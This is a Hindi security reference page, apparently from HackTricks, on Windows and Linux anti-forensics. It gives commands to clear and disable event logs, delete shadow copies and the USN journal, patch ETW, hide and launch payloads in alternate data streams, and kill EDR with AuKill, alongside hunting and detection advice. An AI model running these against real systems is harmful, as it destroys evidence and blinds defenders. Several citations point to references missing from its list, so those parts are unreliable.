# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>एंटी-फॉरेंसिक तकनीकें

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>टाइमस्टैम्प

हमलावर का पता लगने से बचने के लिए **फ़ाइलों के टाइमस्टैम्प बदलने** में रुचि हो सकती है।\
MFT में टाइमस्टैम्प `$STANDARD_INFORMATION` \_\_ और \_\_ `$FILE_NAME` एट्रिब्यूट में मिल सकते हैं।

दोनों एट्रिब्यूट में 4 टाइमस्टैम्प होते हैं: **संशोधन**, **एक्सेस**, **निर्माण**, और **MFT रजिस्ट्री संशोधन** (MACE या MACB)।

**Windows Explorer** और दूसरे टूल **`$STANDARD_INFORMATION`** की जानकारी दिखाते हैं।

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - एंटी-फॉरेंसिक टूल

यह टूल **संशोधित करता है** **`$STANDARD_INFORMATION`** के अंदर टाइमस्टैम्प की जानकारी **लेकिन** **नहीं** **`$FILE_NAME`** के अंदर की जानकारी। इसलिए, **संदिग्ध** **गतिविधि** की **पहचान** करना संभव है।

### Usnjrnl

**USN जर्नल** (Update Sequence Number Journal) NTFS (Windows NT फ़ाइल सिस्टम) की एक सुविधा है, जो वॉल्यूम में हुए बदलावों का रिकॉर्ड रखती है। [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) टूल से इन बदलावों की जाँच की जा सकती है।

![TimeStomp - एंटी-फॉरेंसिक टूल - Usnjrnl: USN जर्नल (Update Sequence Number Journal) NTFS (Windows NT फ़ाइल सिस्टम) की एक सुविधा है, जो वॉल्यूम में हुए बदलावों का रिकॉर्ड रखती है।...](<../../images/image (801).png>)

पिछली छवि **टूल** द्वारा दिखाया गया **आउटपुट** है, जहाँ देखा जा सकता है कि फ़ाइल में कुछ **बदलाव किए गए** थे।

### $LogFile

**फ़ाइल सिस्टम में मेटाडेटा के सभी बदलावों का लॉग रखा जाता है** , इस प्रक्रिया को [राइट-अहेड लॉगिंग](https://en.wikipedia.org/wiki/Write-ahead_logging) कहा जाता है। लॉग किया गया मेटाडेटा `**$LogFile**` नाम की फ़ाइल में रखा जाता है, जो NTFS फ़ाइल सिस्टम की रूट डायरेक्टरी में स्थित होती है। इस फ़ाइल को पार्स करने और बदलावों की पहचान करने के लिए [LogFileParser](https://github.com/jschicht/LogFileParser) जैसे टूल इस्तेमाल किए जा सकते हैं।

![Usnjrnl - $LogFile: फ़ाइल सिस्टम में मेटाडेटा के सभी बदलावों का लॉग राइट-अहेड लॉगिंग नामक प्रक्रिया में रखा जाता है। लॉग किया गया मेटाडेटा $LogFile नाम की फ़ाइल में रखा जाता है, जो रूट...](<../../images/image (137).png>)

फिर से, टूल के आउटपुट में देखा जा सकता है कि **कुछ बदलाव किए गए थे**।

उसी टूल का इस्तेमाल करके यह पता लगाया जा सकता है कि **टाइमस्टैम्प किस समय बदले गए थे**:

![Usnjrnl - $LogFile: उसी टूल का इस्तेमाल करके यह पता लगाया जा सकता है कि टाइमस्टैम्प किस समय बदले गए थे](<../../images/image (1089).png>)

- CTIME: फ़ाइल का निर्माण समय
- ATIME: फ़ाइल का संशोधन समय
- MTIME: फ़ाइल के MFT रजिस्ट्री में संशोधन का समय
- RTIME: फ़ाइल का अभिगम समय

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>`$STANDARD_INFORMATION` और `$FILE_NAME` की तुलना

संदिग्ध रूप से संशोधित फ़ाइलों की पहचान करने का एक और तरीका है, दोनों एट्रिब्यूट के समय की तुलना करके **बेमेल** खोजना।

### <span class="translation-source-anchor" id="nanoseconds"></span>नैनोसेकंड

**NTFS** टाइमस्टैम्प की **परिशुद्धता** **100 नैनोसेकंड** होती है। इसलिए, 2010-10-10 10:10:**00.000:0000 जैसे टाइमस्टैम्प वाली फ़ाइलें मिलना बहुत संदिग्ध है**।

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - एंटी-फॉरेंसिक टूल

यह टूल दोनों एट्रिब्यूट `$STARNDAR_INFORMATION` और `$FILE_NAME` को संशोधित कर सकता है। हालाँकि, Windows Vista के बाद से, इस जानकारी को संशोधित करने के लिए लाइव OS होना आवश्यक है।

## <span class="translation-source-anchor" id="data-hiding"></span>डेटा छिपाना

NFTS में क्लस्टर और न्यूनतम सूचना आकार का उपयोग होता है। इसका अर्थ है कि यदि कोई फ़ाइल डेढ़ क्लस्टर घेरती है, तो **बाकी आधे क्लस्टर का उपयोग कभी नहीं होगा** , जब तक कि फ़ाइल मिटा न दी जाए। फिर, **इस खाली स्थान में डेटा छिपाना** संभव है।

slacker जैसे टूल इस "छिपे हुए" स्थान में डेटा छिपाने की अनुमति देते हैं। हालाँकि, `$logfile` और `$usnjrnl` का विश्लेषण दिखा सकता है कि कुछ डेटा जोड़ा गया था:

![SetMace - एंटी-फॉरेंसिक टूल - डेटा छिपाना: slacker जैसे टूल इस "छिपे हुए" स्थान में डेटा छिपाने की अनुमति देते हैं। हालाँकि, $logfile और $usnjrnl का विश्लेषण दिखा सकता है कि...](<../../images/image (1060).png>)

इसके बाद, FTK Imager जैसे टूल का उपयोग करके खाली स्थान से डेटा प्राप्त करना संभव है। ध्यान दें कि इस प्रकार के टूल सामग्री को अस्पष्ट या एन्क्रिप्ट करके सहेज सकते हैं।

## UsbKill

यह एक ऐसा टूल है जो USB पोर्ट में कोई भी बदलाव पता चलने पर **कंप्यूटर बंद कर देगा**।\
इसे खोजने का एक तरीका चल रही प्रक्रियाओं का निरीक्षण करना और **चल रही हर Python स्क्रिप्ट की समीक्षा करना** है।

## <span class="translation-source-anchor" id="live-linux-distributions"></span>लाइव Linux डिस्ट्रीब्यूशन

ये डिस्ट्रीब्यूशन **RAM मेमोरी के भीतर चलते हैं**। इन्हें पहचानने का एकमात्र तरीका **यह है कि NTFS फ़ाइल सिस्टम को लिखने की अनुमति के साथ माउंट किया गया हो**। यदि इसे केवल पढ़ने की अनुमति के साथ माउंट किया गया है, तो घुसपैठ का पता लगाना संभव नहीं होगा।

## <span class="translation-source-anchor" id="secure-deletion"></span>सुरक्षित विलोपन

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Windows में विलंबित स्व-विलोपन

चल रही Windows इमेज लॉक हो सकती है, जबकि उसकी प्रक्रिया सक्रिय हो। कोई प्रक्रिया विलोपन का काम किसी चाइल्ड `cmd.exe` को सौंप सकती है, टाइमर के रूप में `choice` का उपयोग कर सकती है, और शेल के `del` तक पहुँचने से पहले बाहर निकल सकती है। इस विलंब से मूल प्रक्रिया अपना इमेज हैंडल छोड़ देती है; पथ में रिक्त स्थान होने पर पूरा पथ उद्धरण चिह्नों में देना आवश्यक है।<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

जब यह स्ट्रिंग किसी अन्य इंटरैक्टिव `cmd` प्रॉम्प्ट से टाइप करने के बजाय सीधे `cmd.exe` के तर्क के रूप में दी जाती है, तो `^&` के बजाय `&` और `^>nul` के बजाय `>nul` का उपयोग करें। इससे डायरेक्टरी एंट्री हट जाती है; यह **सुरक्षित मिटाना नहीं है** और निष्पादन, टास्क, फ़ाइल सिस्टम जर्नल या अन्य फॉरेंसिक निशान नहीं हटाता। ऐसे अल्पकालिक `cmd.exe` चाइल्ड प्रोसेस खोजें जिनकी कमांड लाइन में `choice /T`, `Del` और पैरेंट इमेज पाथ शामिल हों।<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>विंडोज़ कॉन्फ़िगरेशन

फॉरेंसिक जाँच को बहुत कठिन बनाने के लिए विंडोज़ की लॉगिंग की कई विधियों को अक्षम किया जा सकता है।

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>टाइमस्टैम्प अक्षम करें - UserAssist

यह एक रजिस्ट्री कुंजी है जो उपयोगकर्ता द्वारा हर एक्ज़ीक्यूटेबल चलाए जाने की तारीख और समय दर्ज करती है।

UserAssist को अक्षम करने के लिए दो चरणों की आवश्यकता होती है:

1. यह संकेत देने के लिए कि हम UserAssist को अक्षम करना चाहते हैं, दो रजिस्ट्री कुंजियों `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` और `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`—दोनों का मान शून्य पर सेट करें।
2. ऐसे दिखने वाले अपने रजिस्ट्री सबट्री साफ़ करें: `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`।

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>टाइमस्टैम्प अक्षम करें - Prefetch

यह Windows सिस्टम के प्रदर्शन को बेहतर बनाने के उद्देश्य से चलाए गए एप्लिकेशन की जानकारी सहेजता है। हालाँकि, यह फॉरेंसिक कार्यों के लिए भी उपयोगी हो सकता है।

- `regedit` चलाएँ
- फ़ाइल पाथ `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters` चुनें
- `EnablePrefetcher` और `EnableSuperfetch` दोनों पर राइट-क्लिक करें
- इनमें से प्रत्येक का मान 1 (या 3) से बदलकर 0 करने के लिए Modify चुनें
- रीस्टार्ट करें

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>टाइमस्टैम्प अक्षम करें - अंतिम एक्सेस समय

जब भी Windows NT सर्वर पर किसी NTFS वॉल्यूम से कोई फ़ोल्डर खोला जाता है, तो सिस्टम **सूची में मौजूद हर फ़ोल्डर के टाइमस्टैम्प फ़ील्ड को अपडेट** करने में समय लगाता है; इसे अंतिम एक्सेस समय कहते हैं। बहुत अधिक उपयोग किए जाने वाले NTFS वॉल्यूम पर इससे प्रदर्शन प्रभावित हो सकता है।

1. रजिस्ट्री एडिटर (Regedit.exe) खोलें।
2. `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem` पर जाएँ।
3. `NtfsDisableLastAccessUpdate` खोजें। यदि यह मौजूद नहीं है, तो यह DWORD जोड़ें और इसका मान 1 सेट करें, जिससे यह प्रक्रिया अक्षम हो जाएगी।
4. रजिस्ट्री एडिटर बंद करें और सर्वर रीबूट करें।

### <span class="translation-source-anchor" id="delete-usb-history"></span>USB इतिहास हटाएँ

सभी **USB डिवाइस एंट्री** Windows रजिस्ट्री में **USBSTOR** रजिस्ट्री कुंजी के अंतर्गत संग्रहीत होती हैं। इसमें ऐसी सबकुंजियाँ होती हैं जो आपके PC या लैपटॉप में USB डिवाइस प्लग करते ही बन जाती हैं। यह कुंजी यहाँ मिलेगी: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`। **इसे हटाने** से USB इतिहास मिट जाएगा।\
आप यह सुनिश्चित करने के लिए [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) टूल का भी उपयोग कर सकते हैं कि आपने उन्हें हटा दिया है (और उन्हें हटाने के लिए भी)।

USB के बारे में जानकारी सहेजने वाली एक अन्य फ़ाइल `setupapi.dev.log` है, जो `C:\Windows\INF` में होती है। इसे भी हटाया जाना चाहिए।

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>शैडो कॉपीज़ अक्षम करें

**सूचीबद्ध करें** `vssadmin list shadowstorage` से शैडो कॉपीज़\
**हटाएँ** `vssadmin delete shadow` चलाकर

आप [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html) में दिए गए चरणों का पालन करके GUI के माध्यम से भी उन्हें हटा सकते हैं

शैडो कॉपीज़ अक्षम करने के लिए [यहाँ दिए गए चरण](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Windows स्टार्ट बटन पर क्लिक करने के बाद, टेक्स्ट खोज बॉक्स में "services" टाइप करके Services प्रोग्राम खोलें।
2. सूची में "Volume Shadow Copy" ढूँढें, उसे चुनें, फिर राइट-क्लिक करके Properties खोलें।
3. "Startup type" ड्रॉप-डाउन मेनू से Disabled चुनें, फिर Apply और OK पर क्लिक करके बदलाव की पुष्टि करें।

रजिस्ट्री में शैडो कॉपी में कॉपी की जाने वाली फ़ाइलों का कॉन्फ़िगरेशन बदलना भी संभव है`HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>हटाई गई फ़ाइलों को अधिलेखित करें

- आप **Windows टूल** का उपयोग कर सकते हैं: `cipher /w:C` इससे cipher को C ड्राइव में उपलब्ध अप्रयुक्त डिस्क स्थान से कोई भी डेटा हटाने का निर्देश मिलेगा।
- आप [**Eraser**](https://eraser.heidi.ie) जैसे टूल का भी उपयोग कर सकते हैं

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Windows इवेंट लॉग हटाएँ

- Windows + R --> eventvwr.msc --> "Windows Logs" को विस्तृत करें --> हर श्रेणी पर राइट-क्लिक करें और "Clear Log" चुनें
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Windows इवेंट लॉग अक्षम करें

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Services अनुभाग में "Windows Event Log" सेवा अक्षम करें
- `WEvtUtil.exec clear-log` या `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>$UsnJrnl अक्षम करें

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>उन्नत लॉगिंग और ट्रेस से छेड़छाड़ (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>PowerShell ScriptBlock/Module लॉगिंग

Windows 10/11 और Windows Server के हाल के संस्करण **PowerShell के विस्तृत फॉरेंसिक आर्टिफ़ैक्ट** 
`Microsoft-Windows-PowerShell/Operational` के अंतर्गत (इवेंट 4104/4105/4106) रखते हैं।  
हमलावर इन्हें चलते-चलते अक्षम या मिटा सकते हैं:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

डिफेंडर्स को उन रजिस्ट्री कुंजियों में बदलावों और बड़ी संख्या में PowerShell इवेंट हटाए जाने पर नज़र रखनी चाहिए।

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>ETW (Windows के लिए इवेंट ट्रेसिंग) पैच

एंडपॉइंट सुरक्षा उत्पाद ETW पर बहुत अधिक निर्भर करते हैं। 2024 की एक लोकप्रिय बचाव तकनीक यह है कि मेमोरी में `ntdll!EtwEventWrite`/`EtwEventWriteFull` को
पैच किया जाए, ताकि हर ETW कॉल `STATUS_SUCCESS`
लौटाए और इवेंट उत्सर्जित न हो:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

सार्वजनिक PoC (जैसे `EtwTiSwallow`) इसी प्रिमिटिव को PowerShell या C++ में लागू करते हैं।  
चूँकि यह पैच **प्रोसेस-स्थानीय** होता है, इसलिए अन्य प्रोसेसों के भीतर चल रहे EDR इसे शायद न पकड़ पाएं।<sup>[[5]](#references)</sup>
पहचान: मेमोरी में मौजूद `ntdll` की तुलना डिस्क पर मौजूद प्रति से करें, या यूज़र-मोड से पहले हुक लगाएं।

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>वैकल्पिक डेटा स्ट्रीम (ADS) की वापसी

2023 के मैलवेयर अभियानों (जैसे **FIN12** लोडर) में पारंपरिक स्कैनरों की नज़र से बचने के लिए सेकंड-स्टेज बाइनरी को
ADS के भीतर रखा गया पाया गया है:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

स्ट्रीम की गणना `dir /R`, `Get-Item -Stream *` या Sysinternals `streams64.exe` से करें।
होस्ट फ़ाइल को FAT/exFAT में या SMB के ज़रिए कॉपी करने पर छिपी हुई स्ट्रीम हट जाएगी, और जांचकर्ता इसका उपयोग
पेलोड को पुनर्प्राप्त करने के लिए कर सकते हैं।

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD और “AuKill” (2023)

रैनसमवेयर घुसपैठों में **फॉरेंसिक-रोधी उपायों** के लिए Bring-Your-Own-Vulnerable-Driver का नियमित रूप से इस्तेमाल किया जाने लगा है।  
ओपन-सोर्स टूल **AuKill** एक हस्ताक्षरित लेकिन असुरक्षित ड्राइवर (`procexp152.sys`) लोड करता है, ताकि
EDR और फॉरेंसिक सेंसरों को **एन्क्रिप्शन और लॉग नष्ट करने से पहले** निलंबित या समाप्त किया जा सके:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

बाद में ड्राइवर हटा दिया जाता है, जिससे बहुत कम निशान बचते हैं।<sup>[[1]](#references)</sup>  
निवारण: Microsoft की असुरक्षित-ड्राइवर ब्लॉकलिस्ट (HVCI/SAC) सक्षम करें,
और उपयोगकर्ता द्वारा लिखे जा सकने वाले पथों से कर्नेल-सेवा बनाए जाने पर अलर्ट दें।

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Linux में फॉरेंसिक-रोधी उपाय: स्वयं-पैचिंग और क्लाउड C2 (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>पहचान कम करने के लिए समझौता की गई सेवाओं को स्वयं-पैच करना (Linux)
हमलावर किसी सेवा का शोषण करने के तुरंत बाद उसे तेज़ी से “स्वयं-पैच” कर रहे हैं, ताकि दोबारा शोषण रोका जा सके और भेद्यता-आधारित पहचान दबाई जा सके। विचार यह है कि असुरक्षित घटकों को नवीनतम वैध अपस्ट्रीम बाइनरी/JAR से बदला जाए, ताकि स्कैनर होस्ट को पैच किया हुआ बताएं, जबकि पर्सिस्टेंस और C2 बने रहें।<sup>[[3]](#references)</sup>

उदाहरण: Apache ActiveMQ OpenWire RCE (CVE‑2023‑46604)।<sup>[[3]](#references)[[4]](#references)</sup>
- शोषण के बाद, हमलावरों ने Maven Central (repo1.maven.org) से वैध JAR डाउनलोड किए, ActiveMQ इंस्टॉलेशन में असुरक्षित JAR हटाए और ब्रोकर को फिर से शुरू किया।
- इससे शुरुआती RCE का रास्ता बंद हो गया, जबकि अन्य पहुँच-मार्ग (cron, SSH कॉन्फ़िगरेशन में बदलाव, अलग C2 इम्प्लांट) बने रहे।

परिचालन उदाहरण (केवल समझाने के लिए)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

फॉरेंसिक/हंटिंग के सुझाव
- सेवा डायरेक्टरी में बिना निर्धारित समय पर हुए बाइनरी/JAR प्रतिस्थापन देखें:
  - Debian/Ubuntu: `dpkg -V activemq` चलाएं और फ़ाइल हैश/पथ की तुलना रिपॉज़िटरी मिरर से करें।
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - डिस्क पर मौजूद ऐसे JAR संस्करण खोजें जिनका स्वामित्व पैकेज मैनेजर के पास न हो, या ऐसे प्रतीकात्मक लिंक देखें जिन्हें बाहरी रूप से अपडेट किया गया हो।
- टाइमलाइन: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` समझौते की समयावधि से ctime/mtime का मिलान करने के लिए।
- शेल हिस्ट्री/प्रोसेस टेलीमेट्री: शुरुआती शोषण के तुरंत बाद `repo1.maven.org` या अन्य आर्टिफ़ैक्ट CDN से `curl`/`wget` चलाने के सबूत।
- परिवर्तन प्रबंधन: केवल यह नहीं कि पैच किया हुआ संस्करण मौजूद है, बल्कि यह भी सत्यापित करें कि “पैच” किसने और क्यों लगाया।

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>बेयरर टोकन और विश्लेषण-रोधी स्टेजर के साथ क्लाउड-सेवा C2
देखी गई कार्य-पद्धति में कई लंबी दूरी वाले C2 मार्गों और विश्लेषण-रोधी पैकेजिंग का संयोजन था:<sup>[[3]](#references)</sup>
- सैंडबॉक्सिंग और स्थैतिक विश्लेषण में बाधा डालने के लिए पासवर्ड-संरक्षित PyInstaller ELF लोडर (जैसे, एन्क्रिप्टेड PYZ, `/_MEI*` के अंतर्गत अस्थायी निष्कर्षण)।
  - संकेतक: `strings` में `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS` जैसे परिणाम।
  - रनटाइम आर्टिफ़ैक्ट: `/tmp/_MEI*` या कस्टम `--runtime-tmpdir` पथों पर निष्कर्षण।
- हार्डकोड किए गए OAuth बेयरर टोकन का उपयोग करने वाला Dropbox-आधारित C2
  - नेटवर्क संकेतक: `api.dropboxapi.com` / `content.dropboxapi.com` के साथ `Authorization: Bearer <token>`।
  - प्रॉक्सी/NetFlow/Zeek/Suricata में उन सर्वर वर्कलोड से Dropbox डोमेन पर जाने वाले HTTPS ट्रैफ़िक की तलाश करें जो आम तौर पर फ़ाइलें सिंक नहीं करते।
- टनलिंग के ज़रिए समानांतर/बैकअप C2 (जैसे, Cloudflare Tunnel `cloudflared`), ताकि एक चैनल अवरुद्ध होने पर भी नियंत्रण बना रहे।
  - होस्ट IOCs: `cloudflared` प्रक्रियाएँ/यूनिट, `~/.cloudflared/*.json` पर कॉन्फ़िगरेशन, और Cloudflare एज तक आउटबाउंड 443।

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>पहुँच बनाए रखने के लिए स्थायित्व और “सुरक्षा-कठोरता को उलटना” (Linux के उदाहरण)
हमलावर अक्सर स्वयं-पैचिंग के साथ टिकाऊ पहुँच के रास्ते भी बनाते हैं:<sup>[[3]](#references)</sup>
- Cron/Anacron: आवधिक निष्पादन के लिए प्रत्येक `/etc/cron.*/` निर्देशिका में `0anacron` स्टब में बदलाव।
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- SSH कॉन्फ़िगरेशन की सुरक्षा-कठोरता को उलटना: रूट लॉगिन सक्षम करना और कम विशेषाधिकार वाले खातों के डिफ़ॉल्ट शेल बदलना।
  - रूट लॉगिन सक्षम किए जाने की जाँच करें:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - सिस्टम खातों (जैसे, `games`) पर संदिग्ध इंटरैक्टिव शेल की तलाश करें:
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- डिस्क पर छोड़े गए यादृच्छिक, छोटे नाम वाले बीकन आर्टिफ़ैक्ट (8 वर्णमाला अक्षर), जो क्लाउड C2 से भी संपर्क करते हैं:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

रक्षकों को इन आर्टिफ़ैक्ट को बाहरी जोखिम और सेवा-पैचिंग घटनाओं के साथ जोड़कर देखना चाहिए, ताकि शुरुआती शोषण को छिपाने के लिए इस्तेमाल किए गए फॉरेंसिक-साक्ष्य मिटाने वाले स्वयं-सुधार का पता लगाया जा सके।

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>स्टैटिक एम्बेडेड-शेल निष्पादन

एम्बेडेड इंटरप्रेटर और कमांड कार्यान्वयनों वाला स्क्रिप्ट रैपर, `/bin/sh` और अलग यूटिलिटी प्रक्रियाएँ शुरू करने के बजाय, समर्थित शेल ऑपरेशनों को एक ही निष्पादन योग्य फ़ाइल के भीतर चला सकता है। HimitsuShell ऐसा स्टैटिक musl बाइनरी बनाता है। [SHc रैपर](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md) के विपरीत, इसके अंतर्निहित कमांड को होस्ट शेल या अलग यूटिलिटी प्रक्रिया शुरू करने की ज़रूरत नहीं होती। असमर्थित कमांड सिस्टम शेल पर वापस जा सकते हैं।<sup>[[9]](#references)</sup>

इससे शेल-प्रक्रिया और चाइल्ड-`execve` की दृश्यता कम हो जाती है।<sup>[[9]](#references)</sup> रैपर प्रक्रिया और इसके सिस्टम कॉल कर्नेल ट्रेसपॉइंट के ज़रिए देखे जा सकते हैं, इसलिए कर्नेल ट्रेसिंग से भी अदृश्य होने के प्रोजेक्ट के दावे को शाब्दिक रूप से नहीं लेना चाहिए।<sup>[[9]](#references)[[11]](#references)</sup>

प्रलेखित x86_64 बिल्ड के लिए, इनपुट का नाम `launcher.sh` रखें और कंपाइल करने से पहले उसे कंटेनर में कॉपी करें। आउटपुट `safeLauncher` है:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

सार्वजनिक `compile.sh` स्क्रिप्ट को AES-256-CTR से एन्क्रिप्ट करता है, समाप्ति मान और मध्यवर्ती कुंजियों/IV को AES-256-CBC से एन्क्रिप्ट करता है, एन्क्रिप्ट की गई फ़ाइलों को `xxd -i` से C arrays में बदलता है, और उन्हें `lib.bc` के साथ `-static -s` का उपयोग करके लिंक करता है। अंतिम एन्क्रिप्शन कुंजी और IV भी एम्बेड किए जाते हैं, इसलिए यह सामान्य स्थिर विश्लेषण से बचाव है—ऐसा रहस्य नहीं जिसे कभी पुनः प्राप्त न किया जा सके।<sup>[[10]](#references)</sup>

डिफ़ॉल्ट LLVM पास `-sobf` और `-sub` हैं। बिल्ड करने से पहले प्रलेखित विकल्पों, जैसे कंट्रोल-फ़्लो फ़्लैटनिंग (`fla`) या भ्रामक कंट्रोल फ़्लो (`bcf`), को सक्षम करने के लिए `/var/work/compile.sh` संपादित करें।<sup>[[9]](#references)[[10]](#references)</sup>

इस रैपर पर निर्भर होने से पहले स्क्रिप्ट की अनुकूलता जाँचें: परियोजना POSIX शेल सिंटैक्स को लक्ष्य बनाती है, चेतावनी देती है कि Bash/Zsh स्क्रिप्ट विफल हो सकती हैं, और कहती है कि इसके अंतर्निहित सेट से बाहर के कमांड सिस्टम शेल चलाते हैं।<sup>[[9]](#references)</sup>

फ़्लैटन किए गए कंट्रोल फ़्लो के विश्लेषण के लिए, [संकीर्ण निष्पादन स्लाइस के साथ फ़्लैटन किए गए कंट्रोल फ़्लो को बायपास करना](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice) देखें।

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Sophos X-Ops – AuKill: EDR को निष्क्रिय करने वाला हथियारबंद, असुरक्षित ड्राइवर (मार्च 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – गुप्त रूप से काम करने के लिए EtwEventWrite को पैच करना: पहचान और हंटिंग (जून 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – स्थायित्व के लिए पैचिंग: DripDropper Linux मैलवेयर क्लाउड में कैसे फैलता है](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Apache ActiveMQ OpenWire दूरस्थ कोड निष्पादन (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
